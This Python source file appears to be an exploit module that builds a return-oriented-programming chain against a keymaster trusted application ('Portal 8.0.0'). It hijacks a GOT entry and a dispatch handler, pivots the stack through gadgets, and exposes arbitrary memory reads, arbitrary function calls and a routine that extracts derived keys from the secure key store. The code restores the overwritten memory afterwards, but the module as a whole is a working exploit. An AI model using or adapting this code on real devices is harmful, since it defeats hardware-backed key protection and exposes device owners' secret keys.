#!/usr/bin/env python3
"""Reusable Portal 8.0.0 keymaster64 ROP context.

Builds on the kmportal primitives and exposes:
  * arbitrary read through the TA memcpy ROP call (0x80-byte chunks are safe);
  * an arbitrary function call whose target receives x0 = a pointer into the
    request buffer, x1 and x2 = controlled request-buffer pointers (the
    libqsee call gadget at lib+0x49FAC forces x0 = x20 and loads the callee
    from [x20+0x138]).

All writes to the handler/GOT are restored in close() before the groomed
operations are finished.  The TA must already be alive at the addresses given.
"""
import pathlib
import struct
import sys
import time

HERE = str(pathlib.Path(__file__).resolve().parent)
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import kmportal as kp
import kmrop as kr
import kmraw

CHUNK = 0x80
# The request body starts 4 bytes after the 16-byte-aligned shared buffer.
# The reply view handed to callers is request_body = sb[4:], so all public
# offsets below are body offsets.  The aligned call stack lives at
# sb+0xD00..0xDA0 (= body+0xCFC..0xD9C); caller data lives above it.
CALL_STR_OFF = 0xE04
CALL_SLOT1_OFF = 0xEC4
CALL_SLOT2_OFF = 0xECC
CALL_SLOT3_OFF = 0xED4
DERIVE_OUT_OFF = 0xDFC      # body offset == sb+0xE00 (8-byte aligned)


class RopContext:
    def __init__(self, image, lib, verbose=True):
        self.image = image
        self.lib = lib
        self.verbose = verbose
        self.sess = kp.Session(rsplen=0x200)
        self.overwritten = False
        self.orig_got = None
        self.req_va = None
        self.x20 = None
        self.x29_orig = None
        self.installed = False

    def log(self, *a):
        if self.verbose:
            print(*a, flush=True)

    def __enter__(self):
        self.open()
        return self

    def __exit__(self, exc_type, exc, tb):
        self.close()
        return False

    def open(self):
        s = self.sess
        try:
            self.log('GET_VERSION before: %d' % kp.status(s.ch.send(bytes.fromhex('00020000'))))
            kr.setup_reader(s)
        except Exception:
            # Never leak the 14-16 live Keymaster operations when the groom
            # geometry or the selftest fails: finish everything before closing.
            try:
                s.cleanup()
            finally:
                s.close()
            raise
        got_addr = self.image + kr.GOT_ERR_FATAL
        handler_addr = self.image + kr.HANDLER_FIELD
        self.got_addr = got_addr
        self.handler_addr = handler_addr
        self.orig_got = struct.unpack('<Q', kr.read16(s, got_addr)[:8])[0]
        cur_handler = struct.unpack('<Q', kr.read16(s, handler_addr)[:8])[0]
        self.log('orig GOT @%#x = %#x (lib+%#x)' % (got_addr, self.orig_got, self.orig_got - self.lib))
        self.log('handler @%#x = %#x (expected %#x)' % (handler_addr, cur_handler, self.image + kr.ORIG_HANDLER))
        if cur_handler != self.image + kr.ORIG_HANDLER:
            raise RuntimeError('handler field mismatch; refusing to write')
        if not (self.lib < self.orig_got < self.lib + 0x100000):
            raise RuntimeError('GOT does not point into assumed libqsee base; refusing to write')
        kr.write_mem(s, got_addr, struct.pack('<Q', self.image + kr.TA_G1))
        self.overwritten = True
        kr.write_mem(s, handler_addr, struct.pack('<Q', self.image + kr.TA_PIVOT))
        self.installed = True
        r = s.ch.raw_rop(kr.build_rop(self.image, kr.TA_EXIT))
        self.req_va = kr.status_of(r) & 0xFFFFFFFF
        if not self.req_va or (self.req_va & 3):
            raise RuntimeError('A1 failed: %#x' % self.req_va)
        r = s.ch.raw_rop(kr.build_rop(self.image, kr.TA_X0X20,
                                     [kr.JUNK, kr.JUNK, kr.JUNK, self.image + kr.TA_EXIT]))
        self.x20 = kr.status_of(r) & 0xFFFFFFFF
        if not self.x20 or (self.x20 & 7) or self.x20 == self.req_va:
            raise RuntimeError('A2 failed: %#x' % self.x20)
        self.x29_orig = (self.x20 - 0x18) & 0xFFFFFFFF
        self.log('A1 req_va=%#x A2 x20=%#x x29_orig=%#x' % (self.req_va, self.x20, self.x29_orig))

    def read(self, addr, n):
        """Read n bytes in 0x80-byte ROP memcpy calls."""
        out = bytearray()
        off = 0
        while off < n:
            take = min(CHUNK, n - off)
            w = ([kr.JUNK] * 4 + [addr + off, self.req_va + kr.READ_OFF, take, self.lib + kr.LIB_CALL] +
                 [kr.JUNK] * 6 +
                 [self.x29_orig, self.image + kr.TA_ZEROPOP, kr.JUNK, kr.JUNK,
                  self.x29_orig, self.image + kr.TA_EXIT])
            req = kr.build_rop(self.image, kr.TA_POP, w,
                               [(4 + kr.READ_OFF + 0x138,
                                 struct.pack('<Q', self.image + kr.TA_MEMCPY))])
            r = self.sess.ch.raw_rop(req)
            st = kr.status_of(r)
            data = bytes(r['req'][4 + kr.READ_OFF:4 + kr.READ_OFF + take])
            if st != 0:
                raise RuntimeError('ROP read %#x len %#x -> status %d' % (addr + off, take, st))
            out.extend(data)
            off += take
        return bytes(out)

    def _invoke(self, func, blob, x1, x2, caller_extras=()):
        """Aligned-stack call: x0 = req_va+CALL_STR_OFF, x1/x2 explicit.

        The request body starts 4 bytes into a 16-byte-aligned shared buffer,
        so the initial ROP chain has SP misaligned by 4.  Scalar epilogues
        tolerate that, but libqsee helpers that spill q0 with
        ``stp q0,q0,[sp,#...]`` do not.  This chain uses the 0x9ec0 epilogue
        to load x23=sb+0xC00, x29=x29_orig and x30=TA_PIVOT; TA_PIVOT sets
        SP=sb+0xC00, its canary failure goes through the hijacked
        qsee_err_fatal GOT slot to TA_G1, and TA_G1 advances SP to sb+0xD00.
        """
        if len(blob) > 0x138:
            raise ValueError('blob too long (max 0x138 bytes before the call slot)')
        x20 = self.req_va + CALL_STR_OFF
        image = self.image
        # Initial TA_POP -> seven TA_G1 hops -> 0x9ec0 epilogue at SP=sb+0x844.
        w0 = [kr.JUNK] * 7 + [image + kr.TA_G1]
        extras = []
        for i in range(6):
            extras.append((4 + 0x230 + i * 0x100, struct.pack('<Q', image + kr.TA_G1)))
        extras.append((4 + 0x830, struct.pack('<Q', image + 0x9EC0)))
        # Frame consumed by the 0x9ec0 epilogue at SP=body+0x840.
        align_frame = [
            kr.JUNK, kr.JUNK,
            kr.JUNK, self.req_va + 0xBFC,   # x23 = sb+0xC00 = req_va+0xBFC
            kr.JUNK, kr.JUNK,
            kr.JUNK, kr.JUNK,
            self.x29_orig,                  # x29 -> dispatcher frame
            image + kr.TA_PIVOT,            # x30 -> mov sp,x23; canary -> GOT -> TA_G1
        ]
        extras.append((4 + 0x840, kr.qwords(align_frame)))
        # TA_G1 at SP=sb+0xC00 loads its return address from sb+0xCF0
        # (= body+0xCEC), then advances SP to sb+0xD00 (= body+0xCFC).
        extras.append((4 + 0xCEC, struct.pack('<Q', image + kr.TA_POP)))
        # Real TA_POP chain at SP=sb+0xD00.
        w = ([kr.JUNK] * 4 + [x1, x20, x2, self.lib + kr.LIB_CALL] + [kr.JUNK] * 6 +
             [self.x29_orig, self.image + kr.TA_ZEROPOP, kr.JUNK, kr.JUNK,
              self.x29_orig, self.image + kr.TA_EXIT])
        extras += [
            (4 + 0xCFC, kr.qwords(w)),
            (4 + CALL_STR_OFF, blob),
            (4 + CALL_STR_OFF + 0x138, struct.pack('<Q', func)),
            *caller_extras,
        ]
        req = kr.build_rop(self.image, kr.TA_POP, w0, extras)
        r = self.sess.ch.raw_rop(req)
        st = kr.status_of(r)
        view = bytes(r['req'])[4:]
        return {'status': st, 'body': view, 'raw': r}

    def call_with_pointer(self, func, blob, x1_off=None, x2_off=None):
        """Call func(x0=req_va+CALL_STR_OFF, x1=req_va+x1_off, x2=req_va+x2_off).

        `blob` is written at request-body offset CALL_STR_OFF.  The callee
        pointer is installed at blob offset 0x138.  Output slots are zeroed
        and returned in body[offset:offset+8].
        """
        if x1_off is None:
            x1_off = CALL_SLOT1_OFF
        if x2_off is None:
            x2_off = CALL_SLOT2_OFF
        extras = [(4 + x1_off, b'\0' * 8), (4 + x2_off, b'\0' * 8)]
        return self._invoke(func, blob, self.req_va + x1_off,
                            self.req_va + x2_off, extras)

    def call_plain(self, func, blob, x1=0, x2=0, caller_extras=()):
        """Call func(x0=req_va+CALL_STR_OFF, x1, x2) with raw x1/x2 values."""
        return self._invoke(func, blob, x1, x2, caller_extras)

    def call_with_data(self, func, blob, data, x2_value, data_off=0xE44):
        """Call func(x0=blob, x1=req data, x2=x2_value)."""
        if data_off < 0xDA0 or data_off + len(data) > 0xF00:
            raise ValueError('data_off must be above the aligned ROP stack and below request end')
        return self._invoke(func, blob, self.req_va + data_off, x2_value,
                            [(4 + data_off, data)])

    def call_get_derived_key(self, key_type, out_len=0x20, out_off=DERIVE_OUT_OFF):
        """Call Portal getDerivedKey(type, out_struct, out_len) with a small x0.

        First the shared buffer is pivoted to 16-byte-aligned SP=sb+0xC00,
        then TA_G1 advances to sb+0xD00 and 0x9ec0 loads x23=key_type,
        x21=out_ptr, x20=out_len, x25=target-slot base and x30=0x9f18.
        After getDerivedKey returns (success path only; x19=0 keeps the
        logging call safe), the same epilogue restores a second frame and
        returns through TA_ZEROPOP/TA_EXIT.

        The derived key lands in the request buffer at out_off (0x60-byte
        keymaster_keyblob_t layout: key bytes at +0, length at +0x40).
        """
        if out_off < 0xDA0 or out_off + 0x60 > 0xE7C:
            raise ValueError('out_off must leave room for the 0x60-byte struct and target slot')
        image = self.image
        req_va = self.req_va
        out_ptr = req_va + out_off
        # x25+4 = sb+0xE80 = body+0xE7C, where the call target is stored.
        x25 = req_va + 0xE78
        # Initial TA_POP -> TA_G1 hops -> alignment pivot at sb+0xC00.
        w0 = [kr.JUNK] * 7 + [image + kr.TA_G1]
        extras = []
        for i in range(6):
            extras.append((4 + 0x230 + i * 0x100, struct.pack('<Q', image + kr.TA_G1)))
        extras.append((4 + 0x830, struct.pack('<Q', image + 0x9EC0)))
        # Alignment frame at SP=body+0x840: x23=sb+0xC00, x29=x29_orig,
        # x30=TA_PIVOT (mov sp,x23; canary -> err_fatal GOT -> TA_G1).
        align_frame = [
            kr.JUNK, kr.JUNK,
            kr.JUNK, req_va + 0xBFC,
            kr.JUNK, kr.JUNK,
            kr.JUNK, kr.JUNK,
            self.x29_orig,
            image + kr.TA_PIVOT,
        ]
        extras.append((4 + 0x840, kr.qwords(align_frame)))
        # After TA_G1: SP=sb+0xD00=body+0xCFC, return to 0x9ec0 to load the
        # getDerivedKey call frame from body+0xCFC.
        extras.append((4 + 0xCEC, struct.pack('<Q', image + 0x9EC0)))
        frame1 = [
            x25,              # x25 (ldr x25,[sp],#0x50)
            kr.JUNK,          # unused
            kr.JUNK,          # x24
            key_type,         # x23 = x0
            kr.JUNK,          # x22
            out_ptr,          # x21 = x1 out struct
            out_len,          # x20 = x2 out len
            0,                # x19 = 0 for success-path safe logging
            kr.JUNK,          # x29
            image + 0x9F18,   # x30 = call site
        ]
        extras.append((4 + 0xCFC, kr.qwords(frame1)))
        # Second epilogue frame at SP=body+0xD4C (SP=sb+0xD50).
        frame2 = [kr.JUNK] * 9 + [image + kr.TA_ZEROPOP]
        extras.append((4 + 0xD4C, kr.qwords(frame2)))
        # TA_ZEROPOP at SP=body+0xD9C -> TA_EXIT.
        tail = [kr.JUNK, kr.JUNK, self.x29_orig, image + kr.TA_EXIT]
        extras.append((4 + 0xD9C, kr.qwords(tail)))
        # [x25+4] must contain getDerivedKey (Portal 0x6c9c).
        extras.append((4 + 0xE7C, struct.pack('<Q', image + 0x6C9C)))
        # Zero the output struct so the service sees a clean structure.
        extras.append((4 + out_off, b'\0' * 0x60))
        req = kr.build_rop(image, kr.TA_POP, w0, extras)
        r = self.sess.ch.raw_rop(req)
        st = kr.status_of(r)
        body = bytes(r['req'])[4:]
        key = body[out_off:out_off + out_len]
        declared = struct.unpack_from('<Q', body, out_off + 0x40)[0]
        return {'status': st, 'key': key, 'declared_len': declared,
                'body': body, 'raw': r}

    def close(self):
        s = self.sess
        errors = []
        if self.overwritten:
            try:
                if self.installed:
                    kr.write_mem(s, self.handler_addr, struct.pack('<Q', self.image + kr.ORIG_HANDLER))
                    self.log('restore: handler field -> %#x' % (self.image + kr.ORIG_HANDLER))
                kr.write_mem(s, self.got_addr, struct.pack('<Q', self.orig_got))
                self.log('restore: GOT slot -> %#x' % self.orig_got)
                vh = struct.unpack('<Q', kr.read16(s, self.handler_addr)[:8])[0]
                vg = struct.unpack('<Q', kr.read16(s, self.got_addr)[:8])[0]
                self.log('restore verify: handler=%#x GOT=%#x' % (vh, vg))
                if vh != self.image + kr.ORIG_HANDLER or vg != self.orig_got:
                    errors.append('restore verification mismatch')
            except Exception as e:
                errors.append('restore failed: %r' % (e,))
        try:
            s.cleanup()
        finally:
            s.close()
        if errors:
            raise RuntimeError('; '.join(errors))
